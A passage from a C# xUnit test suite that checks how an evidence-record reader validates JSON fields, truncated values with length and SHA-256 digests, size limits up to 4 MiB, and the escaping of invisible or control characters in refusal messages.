    /// <summary>The fixture as a driver that can tell not-there from null writes it.</summary>
    private static JsonObject Saying(params string[] words)
    {
        var node = FactFixtures.Node(FactFixtures.FailedEvidence);
        node["says"] = new JsonArray([.. words.Select(w => (JsonNode)w)]);
        return node;
    }

    private static string Fingerprint(JsonObject node) => FactFixtures.Whole(AppEvidence.Read(node.ToJsonString())).Fingerprint;

    [Fact]
    public void Evidence_says_what_its_driver_can_say_in_words_this_llamatree_knows_each_once()
    {
        var plain = FactFixtures.Evidence();
        var saying = FactFixtures.Whole(AppEvidence.Read(Saying("absent").ToJsonString()));

        // It is part of what the evidence says: a driver that can tell and saw nothing missing is not one that can't tell.
        Assert.NotEqual(plain.Fingerprint, saying.Fingerprint);
        Assert.Equal("[\"absent\"]", saying.ToJson()["says"]!.ToJsonString());
        Assert.Equal(saying.Fingerprint, Fingerprint(saying.ToJson()));

        // Left out, empty or null it is a driver that can say none of them: one record, written without it.
        foreach (var none in new Action<JsonObject>[] { n => n["says"] = new JsonArray(), n => n["says"] = null })
        {
            var node = FactFixtures.Node(FactFixtures.FailedEvidence);
            none(node);
            var read = FactFixtures.Whole(AppEvidence.Read(node.ToJsonString()));
            Assert.Equal(plain.Fingerprint, read.Fingerprint);
            Assert.False(read.ToJson().ContainsKey("says"));
        }
        Assert.False(plain.ToJson().ContainsKey("says"));

        var refused = new (Action<JsonObject> Change, string Problem)[]
        {
            (n => n["says"] = new JsonArray("absent", "absent"), FactProblem.Invalid),     // a word twice
            (n => n["says"] = new JsonArray("truncated"), FactProblem.Invalid),            // a word this LlamaTree doesn't know
            (n => n["says"] = new JsonArray("absent", "more"), FactProblem.Invalid),
            (n => n["says"] = new JsonArray("Absent"), FactProblem.Invalid),
            (n => n["says"] = new JsonArray(""), FactProblem.Invalid),
            (n => n["says"] = new JsonArray(1), FactProblem.Invalid),
            (n => n["says"] = new JsonArray(true), FactProblem.Invalid),
            (n => n["says"] = "absent", FactProblem.Invalid),                              // a list, and nothing like one
            (n => n["says"] = true, FactProblem.Invalid),
            (n => n["says"] = new JsonObject { ["absent"] = true }, FactProblem.Invalid),
            (n => n["Says"] = new JsonArray("absent"), FactProblem.Unknown),
            (n => n["observed"]!["says"] = new JsonArray("absent"), FactProblem.Unknown),  // said of the evidence, and nowhere else in it
            (n => n["assertions"]![0]!["says"] = new JsonArray("absent"), FactProblem.Unknown),
        };
        foreach (var ((change, problem), i) in refused.Select((c, i) => (c, i)))
        {
            var node = FactFixtures.Node(FactFixtures.FailedEvidence);
            change(node);
            Assert.Equal((i, problem), (i, FactFixtures.RefusedFor(AppEvidence.Read(node.ToJsonString()))));
        }
    }

    [Fact]
    public void Not_there_is_said_only_by_a_driver_that_says_it_can_tell()
    {
        // A driver that doesn't say it can tell not-there from null, and says not-there: one of the two is wrong.
        foreach (var says in new JsonNode?[] { null, new JsonArray() })
        {
            var node = FactFixtures.Node(FactFixtures.FailedEvidence);
            node["assertions"]![1]!["absent"] = true;
            if (says != null) node["says"] = says;
            Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(node.ToJsonString())));
        }

        // One that says it can, and saw the field as null, says the field was there.
        var there = Saying("absent");
        var absent = Saying("absent");
        absent["assertions"]![1]!["absent"] = true;
        Assert.NotEqual(Fingerprint(there), Fingerprint(absent));
    }

    // ---- a value too long to keep ----

    private static string Sha(string text) => "sha256:" + Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(System.Text.Encoding.UTF8.GetBytes(text)));

    private static readonly string Long = string.Concat(Enumerable.Range(0, 5000).Select(i => (char)('a' + i % 26)));

    /// <summary>As much of the beginning of <see cref="Long"/> as may be kept: 4000 characters as it is written, with its quotes.</summary>
    private static readonly string Full = Long[..3998];

    /// <summary>The fixture with json.code seen as the beginning of a longer text.</summary>
    private static JsonObject Cut(string prefix, JsonNode? cut, Action<JsonObject>? more = null)
    {
        var node = FactFixtures.Node(FactFixtures.FailedEvidence);
        var code = node["assertions"]![1]!.AsObject();
        (code["actual"], code["cut"]) = (prefix, cut);
        more?.Invoke(node);
        return node;
    }

    private static JsonObject Whole(long characters, string sha) => new() { ["characters"] = characters, ["sha256"] = sha };

    [Fact]
    public void A_text_too_long_to_keep_is_kept_as_its_beginning_with_how_long_it_was_and_its_digest()
    {
        var node = Cut(Full, Whole(5000, Sha(Long)));
        var e = FactFixtures.Whole(AppEvidence.Read(node.ToJsonString()));
        Assert.Null(e.Problem);

        // Written again it says the same, and is the same evidence.
        var written = e.ToJson()["assertions"]!.AsArray().Select(a => a!.AsObject()).Single(a => (string)a["step"]! == "contained" && (string)a["id"]! == "json.code");
        Assert.Equal(Full, (string)written["actual"]!);
        Assert.Equal((5000L, Sha(Long)), ((long)written["cut"]!["characters"]!, (string)written["cut"]!["sha256"]!));
        Assert.Equal(2, written["cut"]!.AsObject().Count);
        Assert.Equal(1, e.ToJson()["assertions"]!.AsArray().Count(a => a!.AsObject().ContainsKey("cut")));
        Assert.Equal(e.Fingerprint, Fingerprint(e.ToJson()));

        // The beginning alone is another thing seen, and so is a whole of another length or with other contents.
        var prints = new[]
        {
            e.Fingerprint,
            Fingerprint(Cut(Full, null, n => n["assertions"]![1]!.AsObject().Remove("cut"))),
            Fingerprint(Cut(Full, Whole(5001, Sha(Long)))),
            Fingerprint(Cut(Full, Whole(5000, Sha(Long + "!")))),
            Fingerprint(Cut(Long[..3997], Whole(5000, Sha(Long)))),
        };
        Assert.Equal(prints.Length, prints.Distinct().Count());

        // A cut that is null is no cut: the record that doesn't say it, written without it.
        var none = FactFixtures.Whole(AppEvidence.Read(Cut("overlap", null).ToJsonString()));
        Assert.Equal(Fingerprint(Cut("overlap", null, n => n["assertions"]![1]!.AsObject().Remove("cut"))), none.Fingerprint);
        Assert.DoesNotContain("cut", none.ToJson().ToJsonString());

        // It may have held as well as failed, and the beginning is as long as anything kept may be (4000 characters as it is written).
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Cut(Long[..3998], Whole(3999, Sha(Long[..3999])), n => n["assertions"]![1]!["outcome"] = AssertionOutcome.Held).ToJsonString())).Problem);
        // How long the beginning is goes by the text, not by how it is written: 3992 characters here, written as 3998.
        var escaped = "\"\n" + Long[..3990];   // 3992 characters, escaped as 3998 and the quotes
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Cut(escaped, Whole(3993, Sha(escaped + "b"))).ToJsonString())).Problem);
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(escaped, Whole(3992, Sha(escaped))).ToJsonString())));
    }

    [Fact]
    public void A_text_too_long_to_keep_and_not_said_to_be_cut_is_refused()
    {
        // Too long to keep whole is more than 262144 characters as it is written (it was 4000, as every other text of a record still is).
        var tooLong = new string('x', 262143);
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(tooLong, null, n => n["assertions"]![1]!.AsObject().Remove("cut")).ToJsonString())));
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(tooLong, null).ToJsonString())));
        // Saying it was cut doesn't let the beginning be longer than anything kept may be.
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(Long[..3999], Whole(5000, Sha(Long))).ToJsonString())));
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(Long, Whole(5001, Sha(Long + "!"))).ToJsonString())));
    }

    [Fact]
    public void A_cut_is_said_strictly_or_the_evidence_is_refused()
    {
        var sha = Sha(Long);
        var changes = new (string Prefix, JsonNode? Cut, Action<JsonObject>? More, string Problem)[]
        {
            (Full, Whole(3998, sha), null, FactProblem.Invalid),                                   // no longer than its beginning
            (Full, Whole(3997, sha), null, FactProblem.Invalid),
            (Full, Whole(0, sha), null, FactProblem.Invalid),
            (Full, Whole(-9, sha), null, FactProblem.Invalid),
            (Full, new JsonObject { ["characters"] = 5000.5, ["sha256"] = sha }, null, FactProblem.Invalid),
            (Full, new JsonObject { ["characters"] = "5000", ["sha256"] = sha }, null, FactProblem.Invalid),
            (Full, new JsonObject { ["characters"] = null, ["sha256"] = sha }, null, FactProblem.Missing),
            (Full, new JsonObject { ["sha256"] = sha }, null, FactProblem.Missing),
            (Full, new JsonObject { ["characters"] = 5000 }, null, FactProblem.Missing),
            (Full, Whole(5000, sha[7..]), null, FactProblem.Invalid),                              // a digest, said as every digest is
            (Full, Whole(5000, sha.ToUpperInvariant()), null, FactProblem.Invalid),
            (Full, Whole(5000, "sha256:" + sha[7..].ToUpperInvariant()), null, FactProblem.Invalid),
            (Full, Whole(5000, sha[..^1]), null, FactProblem.Invalid),
            (Full, Whole(5000, "sha1:" + sha[7..]), null, FactProblem.Invalid),
            (Full, new JsonObject { ["characters"] = 5000, ["sha256"] = 7 }, null, FactProblem.Invalid),
            (Full, new JsonObject { ["characters"] = 5000, ["sha256"] = sha, ["bytes"] = 5000 }, null, FactProblem.Unknown),
            (Full, new JsonObject { ["Characters"] = 5000, ["characters"] = 5000, ["sha256"] = sha }, null, FactProblem.Unknown),
            (Full, new JsonArray(5000, sha), null, FactProblem.Invalid),                           // an object, and nothing like one
            (Full, JsonValue.Create(true), null, FactProblem.Invalid),
            (Full, JsonValue.Create(5000), null, FactProblem.Invalid),
            // Only a text has a beginning: a number, a list, an object, true and nothing seen have none.
            (Full, Whole(5000, sha), n => n["assertions"]![1]!["actual"] = 201, FactProblem.Invalid),
            (Full, Whole(5000, sha), n => n["assertions"]![1]!["actual"] = true, FactProblem.Invalid),
            (Full, Whole(5000, sha), n => n["assertions"]![1]!["actual"] = new JsonArray("over"), FactProblem.Invalid),
            (Full, Whole(5000, sha), n => n["assertions"]![1]!["actual"] = new JsonObject { ["text"] = "over" }, FactProblem.Invalid),
            (Full, Whole(5000, sha), n => n["assertions"]![1]!["actual"] = null, FactProblem.Invalid),
            // Not looked at, and not there: nothing was seen, so nothing was cut.
            (Full, Whole(5000, sha), n => (n["assertions"]![1]!["actual"], n["assertions"]![1]!["outcome"]) = (null, AssertionOutcome.NotObserved), FactProblem.Invalid),
            (Full, Whole(5000, sha), n => n["assertions"]![1]!["outcome"] = AssertionOutcome.NotObserved, FactProblem.Invalid),
            (Full, Whole(5000, sha), n => (n["says"], n["assertions"]![1]!["actual"], n["assertions"]![1]!["absent"]) = (new JsonArray("absent"), null, true), FactProblem.Invalid),
            (Full, Whole(5000, sha), n => (n["says"], n["assertions"]![1]!["absent"]) = (new JsonArray("absent"), true), FactProblem.Invalid),
            // It is said of one thing seen, and nowhere else in the record.
            (Full, null, n => n["cut"] = Whole(5000, sha), FactProblem.Unknown),
            (Full, null, n => n["assertions"]![1]!["Cut"] = Whole(5000, sha), FactProblem.Unknown),
            (Full, null, n => n["assertions"]![1]!["truncated"] = true, FactProblem.Unknown),
        };
        foreach (var ((prefix, cut, more, problem), i) in changes.Select((c, i) => (c, i)))
            Assert.Equal((i, problem), (i, FactFixtures.RefusedFor(AppEvidence.Read(Cut(prefix, cut, more).ToJsonString()))));

        // The same rows, with the cut said well, are whole: each is refused for what it says and nothing else.
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Cut(Full, Whole(5000, sha)).ToJsonString())).Problem);
    }

    [Fact]
    public void A_cut_keeps_as_much_of_the_beginning_as_may_be_kept()
    {
        // What may be kept of a text is 4000 characters as it is written, quotes and escapes counted; a cut keeps
        // at least 3992 of them, so nobody is shown one character and a digest of something that failed.
        Assert.Equal(4000, FactObject.MaxText);
        string Seen(string prefix, long whole) => FactFixtures.Read(AppEvidence.Record, Cut(prefix, Whole(whole, Sha(Long))).ToJsonString()).Problem ?? "whole";

        Assert.Equal("whole", Seen(Long[..3998], 5000));                             // 4000 as written
        Assert.Equal("whole", Seen(Long[..3990], 5000));                             // 3992 as written: the least
        Assert.Equal(FactProblem.Invalid, Seen(Long[..3989], 5000));                 // 3991 as written
        Assert.Equal(FactProblem.Invalid, Seen(Long[..3000], 5000));
        Assert.Equal(FactProblem.Invalid, Seen("o", 2));                             // one character of two
        Assert.Equal(FactProblem.Invalid, Seen("", 1));                              // none of one
        Assert.Equal(FactProblem.Invalid, Seen("", 5000));
        Assert.Equal(FactProblem.Invalid, Seen("over", 5000));

        // It goes by how the beginning is written, so a text of characters that are written long is cut sooner:
        // 665 of them written as six each are 3992 with the quotes, and 664 are too few.
        Assert.Equal("whole", Seen(new string('\u0001', 665), 5000));
        Assert.Equal(FactProblem.Invalid, Seen(new string('\u0001', 664), 5000));
        // Whatever comes next, a beginning can always be made that long: the longest thing one more character
        // adds is six, or a pair of two, so stopping before the one that would go past 4000 leaves 3995 at least.
        Assert.Equal("whole", Seen(Long[..3993], 5000));                             // 3995: where a driver stops when the next is written as six
        Assert.Equal(FactProblem.Invalid, Seen(Long[..3993] + "\u0001", 5000));      // 4001: with it, more than may be kept
    }

    [Fact]
    public void Nothing_unseen_is_left_in_why_evidence_is_refused()
    {
        // What a driver wrote is quoted in why it was refused, and may hold anything: a line break, a mark that
        // turns the direction of what follows, a character nobody sees. Each is written out, never left to act.
        const string Bad = "ab\u202Ecd\ne\u200Bf\u0007";
        static void Clean(string? why)
        {
            Assert.False(string.IsNullOrWhiteSpace(why));
            Assert.DoesNotContain(why!, c => char.IsControl(c) || AppText.Unseen(c));
        }
        var changes = new (Action<JsonObject> Change, string? Shows)[]
        {
            (n => n["says"] = new JsonArray(Bad), "\\u202E"),
            (n => n["says"] = new JsonArray(new string('\u202E', 300)), "\\u202E"),
            (n => n["purpose"] = Bad, "\\u202E"),
            (n => n["completion"] = Bad, "\\u202E"),
            (n => n["cleanup"] = Bad, "\\u202E"),
            (n => n["assertions"]![1]![Bad] = true, "\\u202E"),                      // a member of a thing seen that is no part of the record
            (n => n[Bad] = true, "\\u202E"),                                         // and one of the record itself
            (n => n["observed"]![Bad] = true, "\\u202E"),
            (n => n["assertions"]![1]!["cut"] = new JsonObject { ["characters"] = 9, ["sha256"] = "sha256:x", [Bad] = 1 }, "\\u202E"),
            (n => n["scenario"] = Bad, null),
            (n => n["assertions"]![1]!["step"] = Bad, null),
            (n => n["assertions"]![1]!["outcome"] = Bad, null),
            (n => n["commit"] = Bad, null),
        };
        foreach (var ((change, shows), i) in changes.Select((c, i) => (c, i)))
        {
            var node = FactFixtures.Node(FactFixtures.FailedEvidence);
            change(node);
            var read = AppEvidence.Read(node.ToJsonString());
            Assert.True(read.Value == null, i.ToString());
            Clean(read.Why);
            if (shows != null) Assert.True(read.Why!.Contains(shows), $"{i}: {read.Why}");
        }
        // A member said twice, by a name with such a character in it.
        var twice = FactFixtures.Text(FactFixtures.FailedEvidence).Replace("\"schema\": 1,", "\"schema\": 1, \"a\\u202Eb\": 1, \"a\\u202Eb\": 2,");
        Assert.Equal(FactProblem.Duplicate, AppEvidence.Read(twice).Problem);
        Clean(AppEvidence.Read(twice).Why);

        // And in what keeps evidence made here from being whole.
        var e = FactFixtures.Evidence();
        foreach (var made in new[] { e with { Purpose = Bad }, e with { Completion = Bad }, e with { Cleanup = Bad }, e with { Says = [Bad] } })
            Clean(made.Problem);
    }

    // ---- a value seen that is long ----

    /// <summary>The fixture with json.code seen as <paramref name="actual"/>, and whatever else is changed.</summary>
    private static JsonObject Seeing(JsonNode? actual, Action<JsonObject>? more = null)
    {
        var node = FactFixtures.Node(FactFixtures.FailedEvidence);
        node["assertions"]![1]!["actual"] = actual;
        more?.Invoke(node);
        return node;
    }

    /// <summary>A list of rows, each with a note, that is at least <paramref name="characters"/> long as it is written in the canonical form.</summary>
    private static JsonArray Rows(int characters)
    {
        var rows = new JsonArray();
        for (var (i, written) = (0, 2); written < characters; i++)
        {
            var row = new JsonObject { ["id"] = i, ["room"] = "r" + i % 7, ["note"] = new string((char)('a' + i % 26), 400), ["from"] = "2030-01-15T08:00:00Z" };
            rows.Add(row);
            written += Canonical.Text(row).Length + 1;
        }
        return rows;
    }

    [Fact]
    public void What_a_driver_read_whole_is_kept_whole_where_it_is_a_list_of_many_rows()
    {
        // Some tens of rows, or one row with a long note in it, are more than any other text of a record may be;
        // what was seen has to be kept whole all the same, or what it comes to can't be worked out from it again.
        var rows = Rows(200 * 1024);
        var written = Canonical.Text(rows);
        Assert.InRange(written.Length, 200 * 1024, 201 * 1024);

        var e = FactFixtures.Whole(AppEvidence.Read(Seeing(rows.DeepClone()).ToJsonString()));
        Assert.Null(e.Problem);
        var seen = e.Assertions.Single(a => a is { Step: "contained", Id: "json.code" });
        Assert.Equal(written, seen.Actual);
        Assert.Null(seen.Cut);

        // Written and read again it is the same evidence, value for value.
        var again = FactFixtures.Whole(AppEvidence.Read(e.ToJson().ToJsonString()));
        Assert.Equal(e.Fingerprint, again.Fingerprint);
        Assert.Equal(written, again.Assertions.Single(a => a is { Step: "contained", Id: "json.code" }).Actual);
        // And one row more or less is other evidence.
        var fewer = (JsonArray)rows.DeepClone();
        fewer.RemoveAt(fewer.Count - 1);
        Assert.NotEqual(e.Fingerprint, Fingerprint(Seeing(fewer)));

        // A long text is kept whole likewise, with nothing said to be cut; and an object.
        var text = new string('x', 200 * 1024);
        var whole = FactFixtures.Whole(AppEvidence.Read(Seeing(text).ToJsonString())).Assertions.Single(a => a.Id == "json.code");
        Assert.Equal((text, (AppCut?)null), (whole.ActualText, whole.Cut));
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Seeing(new JsonObject { ["rows"] = rows.DeepClone(), ["count"] = rows.Count }).ToJsonString())).Problem);

        // A number in it is still kept by its digits, 28 at most: one of more is refused however long the list may be.
        var odd = (JsonArray)rows.DeepClone();
        odd[3]!["id"] = JsonNode.Parse("12345678901234567890123456789");
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Seeing(odd).ToJsonString())));
    }

    [Fact]
    public void What_was_seen_is_262144_characters_at_most_as_it_is_written_and_every_other_text_4000()
    {
        // As it is written in the canonical form, quotes counted: 262144 is kept and one more is not, and why says the number.
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Seeing(new string('x', 262142)).ToJsonString())).Problem);
        var over = AppEvidence.Read(Seeing(new string('x', 262143)).ToJsonString());
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(over));
        Assert.Contains("262144", over.Why);
        Assert.Contains("actual", over.Why);
        // A list likewise: its brackets, commas and quotes are counted.
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Seeing(new JsonArray(new string('x', 262140))).ToJsonString())).Problem);
        var list = AppEvidence.Read(Seeing(new JsonArray(new string('x', 262141))).ToJsonString());
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(list));
        Assert.Contains("262144", list.Why);
        Assert.True(over.Why!.Length < 1000 && list.Why!.Length < 1000);   // why it is refused doesn't repeat it

        // What the scenario expects comes from the approved scenario, where nothing is longer than 4000: it keeps that.
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Seeing(null, n => n["assertions"]![1]!["expected"] = new string('x', 3998)).ToJsonString())).Problem);
        var expected = AppEvidence.Read(Seeing(null, n => n["assertions"]![1]!["expected"] = new string('x', 3999)).ToJsonString());
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(expected));
        Assert.Contains("4000", expected.Why);
        // So does every other text of the record.
        foreach (var name in new[] { "evidenceId", "run", "task", "attempt", "invocation" })
            Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Seeing(null, n => n[name] = new string('x', 4001)).ToJsonString())));
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Seeing(null, n => n["artifacts"]![0]!["id"] = new string('x', 4001)).ToJsonString())));

        // And the beginning of a text that is said to be cut is still what is shown of it: 3992 to 4000, and no more.
        Assert.Null(FactFixtures.Whole(AppEvidence.Read(Cut(Full, Whole(300000, Sha(Long))).ToJsonString())).Problem);
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(Long[..3999], Whole(300000, Sha(Long))).ToJsonString())));
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(Cut(new string('x', 200000), Whole(300000, Sha(Long))).ToJsonString())));
    }

    [Fact]
    public void Evidence_made_here_is_held_to_how_long_what_was_seen_may_be_before_it_is_written()
    {
        Assert.Equal((262144, 4000, 4 * 1024 * 1024), (AppEvidence.MaxValue, FactObject.MaxText, FactObject.MaxBytes));
        var e = FactFixtures.Evidence();
        AppEvidence With(Func<AppAssertion, AppAssertion> change) => e with { Assertions = [.. e.Assertions.Select(a => a.Id == "json.code" ? change(a) : a)] };
        static string Text(int characters) => Canonical.Text(JsonValue.Create(new string('x', characters)));

        Assert.Null(With(a => a with { Actual = Text(AppEvidence.MaxValue - 2) }).Problem);
        Assert.Contains("262144", With(a => a with { Actual = Text(AppEvidence.MaxValue - 1) }).Problem);
        Assert.Null(With(a => a with { Expected = Text(FactObject.MaxText - 2) }).Problem);
        Assert.Contains("4000", With(a => a with { Expected = Text(FactObject.MaxText - 1) }).Problem);
        // The beginning of a text that is cut is no longer than it was.
        Assert.NotNull(With(a => a with { Actual = Text(FactObject.MaxText - 1), Cut = new AppCut(300000, Sha(Long)) }).Problem);
        Assert.Null(With(a => a with { Actual = Text(FactObject.MaxText - 2), Cut = new AppCut(300000, Sha(Long)) }).Problem);

        // Together more than a file may be: said here, where it would otherwise be written and then not read.
        AppEvidence Many(int things) => e with { Assertions = [.. e.Assertions, .. Enumerable.Range(0, things).Select(i => new AppAssertion("contained", "json.n" + i, 10 + i, AssertionOutcome.Failed, "1", Text(250 * 1024)))] };
        Assert.Null(Many(16).Problem);
        Assert.Contains("4194304", Many(17).Problem);
        Assert.Equal(FactProblem.NotJson, AppEvidence.Read(Many(17).ToJson().ToJsonString()).Problem);
        Assert.Equal(Many(16).Fingerprint, FactFixtures.Whole(AppEvidence.Read(Many(16).ToJson().ToJsonString())).Fingerprint);
    }

    [Fact]
    public void A_file_of_evidence_is_four_mebibytes_at_most_whatever_is_in_it()
    {
        // Many things seen, each long and each within what one may be.
        JsonObject Many(int things) => Seeing(null, n =>
        {
            for (var i = 0; i < things; i++)
            {
                var more = n["assertions"]![1]!.DeepClone();
                (more["id"], more["ordinal"], more["actual"]) = ("json.n" + i, 10 + i, new string('x', 250 * 1024));
                n["assertions"]!.AsArray().Add(more);
            }
        });

        var under = Many(16).ToJsonString();
        Assert.InRange(System.Text.Encoding.UTF8.GetByteCount(under), 4000 * 1024, 4 * 1024 * 1024);
        Assert.Equal(20, FactFixtures.Whole(AppEvidence.Read(under)).Assertions.Count);

        var over = Many(17).ToJsonString();
        Assert.True(System.Text.Encoding.UTF8.GetByteCount(over) > 4 * 1024 * 1024);
        var read = AppEvidence.Read(over);
        Assert.Equal(FactProblem.NotJson, FactFixtures.RefusedFor(read));
        Assert.Contains("4194304", read.Why);   // why says how large a record's file may be
        Assert.True(read.Why!.Length < 1000);
    }

    // ---- evidence that is whole can be read back ----

    public static TheoryData<string, string, int> Written() => new()
    {
        { "plain", "x", 250000 },
        { "quotes", "\"", 125000 },                 // written as two in the canonical form, and as six in a file
        { "backslashes", "\\", 125000 },
        { "accents", "é", 250000 },                 // one character, written as six in a file
        { "controls", "\u0001", 43000 },            // six in both
        { "pairs", "\U0001F600", 120000 },          // two units, written as twelve in a file
        { "mixed", "a\"é\u0001\U0001F600 <&>'+", 14000 },
        { "asian", "証拠", 125000 },
    };

    [Theory]
    [MemberData(nameof(Written))]
    public void Evidence_that_is_whole_here_is_read_back_whatever_its_texts_are_made_of(string kind, string unit, int times)
    {
        var e = FactFixtures.Evidence();
        var text = Canonical.Text(JsonValue.Create(string.Concat(Enumerable.Repeat(unit, times))));
        Assert.True(text.Length <= AppEvidence.MaxValue, kind);
        AppEvidence Many(int things, string? last = null) => e with
        {
            Assertions = [.. e.Assertions, .. Enumerable.Range(0, things).Select(i => new AppAssertion("contained", "json.n" + i, 10 + i, AssertionOutcome.Failed, "1", i == things - 1 && last != null ? last : text))],
        };

        // However many long things were seen: either it says here that it is too large, or it is read back as it was.
        var (fit, refused) = (0, 0);
        for (var things = 1; things <= 18; things++)
        {
            var made = Many(things);
            var file = made.ToJson().ToJsonString();
            var bytes = System.Text.Encoding.UTF8.GetByteCount(file);
            var read = AppEvidence.Read(file);
            if (made.Problem == null)
            {
                Assert.True(read.Value != null, $"{kind} x{things}: whole here, {bytes} bytes written, and refused: {read.Why}");
                Assert.Equal(made.Fingerprint, read.Value!.Fingerprint);
                fit++;
            }
            else
            {
                // And it says so only where the file really is too large: nothing that could be read is held back.
                Assert.True(bytes > FactObject.MaxBytes, $"{kind} x{things}: {bytes} bytes written would be read, and here it is said to be: {made.Problem}");
                Assert.Equal(FactProblem.NotJson, read.Problem);
                Assert.Contains("4194304", made.Problem);
                refused++;
            }
        }
        Assert.True(fit >= 1 && refused >= 1, $"{kind}: {fit} fit and {refused} didn't; the limit wasn't crossed");
    }

    [Theory]
    [InlineData("x")]
    [InlineData("\"")]
    [InlineData("é")]
    public void Evidence_is_whole_to_the_very_byte_a_file_may_be(string unit)
    {
        var e = FactFixtures.Evidence();
        var fill = Canonical.Text(JsonValue.Create(string.Concat(Enumerable.Repeat(unit, 262000 / (Canonical.Text(JsonValue.Create(unit)).Length - 2)))));
        static string Plain(int characters) => Canonical.Text(JsonValue.Create(new string('x', characters)));
        // Some things seen that are full of the character, some full of plain ones, and a last plain one of any length.
        AppEvidence With(int filled, int plain, int last) => e with
        {
            Assertions = [.. e.Assertions, .. Enumerable.Range(0, filled + plain + 1).Select(i => new AppAssertion("contained", "json.n" + i, 10 + i, AssertionOutcome.Failed, "1",
                i < filled ? fill : i < filled + plain ? Plain(262142) : Plain(last)))],
        };
        static int Bytes(AppEvidence made) => System.Text.Encoding.UTF8.GetByteCount(made.ToJson().ToJsonString());

        // As many of each as go in, and the last one, each character of it one byte, to end exactly at the limit.
        var (filled, plain) = (1, 0);
        while (Bytes(With(filled + 1, 0, 0)) <= FactObject.MaxBytes) filled++;
        while (Bytes(With(filled, plain + 1, 0)) <= FactObject.MaxBytes) plain++;
        var room = FactObject.MaxBytes - Bytes(With(filled, plain, 0));
        Assert.InRange(room, 0, 262141);

        var exactly = With(filled, plain, room);
        Assert.Equal(FactObject.MaxBytes, Bytes(exactly));
        Assert.Null(exactly.Problem);
        Assert.Equal(exactly.Fingerprint, FactFixtures.Whole(AppEvidence.Read(exactly.ToJson().ToJsonString())).Fingerprint);

        var over = With(filled, plain, room + 1);
        Assert.Equal(FactObject.MaxBytes + 1, Bytes(over));
        Assert.Contains("4194304", over.Problem);
        Assert.Equal(FactProblem.NotJson, AppEvidence.Read(over.ToJson().ToJsonString()).Problem);
    }

    // ---- whole here is exactly what is read back ----

    /// <summary>
    /// Whether <paramref name="e"/>, written as it is kept, is read back as what it is: false where it can't be
    /// written at all, where it is refused, and where what is read says something else (an id, a name or a value
    /// that comes back as another text). Compared member by member here, by nothing the record works out itself.
    /// </summary>
    private static (bool Read, string? Why, string? Fingerprint) Kept(AppEvidence e)
    {
        string file;
        try { file = e.ToJson().ToJsonString(); }
        catch (Exception ex) { return (false, "not written: " + ex.GetType().Name, null); }
        var read = AppEvidence.Read(file);
        if (read.Value is not { } r) return (false, read.Problem + ": " + read.Why, null);
        static string Seen(AppAssertion a) => string.Join("\u0000", a.Step, a.Id, a.Ordinal, a.Outcome, a.Expected, a.Actual, a.Absent, a.Cut?.Characters, a.Cut?.Sha256);
        var same = (r.EvidenceId, r.RunId, r.TaskId, r.AttemptId, r.InvocationId, r.Purpose, r.Commit, r.Tree, r.Base, r.Target, r.LandingId, r.Scenario, r.ScenarioVersion, r.Spec, r.Environment, r.Profile, r.ProfileVersion, r.Driver, r.DriverVersion, r.Observed, r.Completion, r.Cleanup)
                == (e.EvidenceId, e.RunId, e.TaskId, e.AttemptId, e.InvocationId, e.Purpose, e.Commit, e.Tree, e.Base, e.Target, e.LandingId, e.Scenario, e.ScenarioVersion, e.Spec, e.Environment, e.Profile, e.ProfileVersion, e.Driver, e.DriverVersion, e.Observed, e.Completion, e.Cleanup)
            && r.Assertions.Select(Seen).Order(StringComparer.Ordinal).SequenceEqual(e.Assertions.Select(Seen).Order(StringComparer.Ordinal))
            && r.Artifacts.OrderBy(a => a.Id, StringComparer.Ordinal).SequenceEqual(e.Artifacts.OrderBy(a => a.Id, StringComparer.Ordinal))
            && r.Says.Order(StringComparer.Ordinal).SequenceEqual(e.Says.Order(StringComparer.Ordinal));
        return same ? (true, null, r.Fingerprint) : (false, "read back as something else", null);
    }

    private static string Deep(int levels, bool lists = true) => string.Concat(Enumerable.Repeat(lists ? "[" : "{\"a\":", levels)) + "1" + string.Concat(Enumerable.Repeat(lists ? "]" : "}", levels));

    /// <summary>Evidence made of parts picked by <paramref name="random"/>, most of them good and some of each kind that isn't.</summary>
    private static AppEvidence Generated(Random random, AppEvidence from)
    {
        T Pick<T>(params T[] of) => of[random.Next(of.Length)];
        // One piece in three is made with little wrong in it, so that enough are whole for both answers to be tried.
        var mood = random.Next(3) == 0 ? 1 : 25;
        bool Rarely(int oneIn = 12) => random.Next(oneIn * mood) == 0;
        var commit = "5e4d3c2b1a0f9e8d7c6b5a493827160f5e4d3c2b";
        var digest = "sha256:" + new string('a', 64);
        string? Id(string good) => !Rarely() ? good : Pick<string?>("", " ", "\u00A0", "\u2003\u2003", "\u3000", "a b", "a\u00A0b", "\u00A0a", new string('x', 400), new string('x', 401), "\uD800", "a\uDC00b", "\u0085", "é", "a\tb", null, "\u200B", "x\u202Ey");
        string? Name(string good) => !Rarely() ? good : Pick<string?>("", "a b", ".a", "a.", new string('x', 200), new string('x', 201), "é", "\uD800", null, "json.a", "a/b");
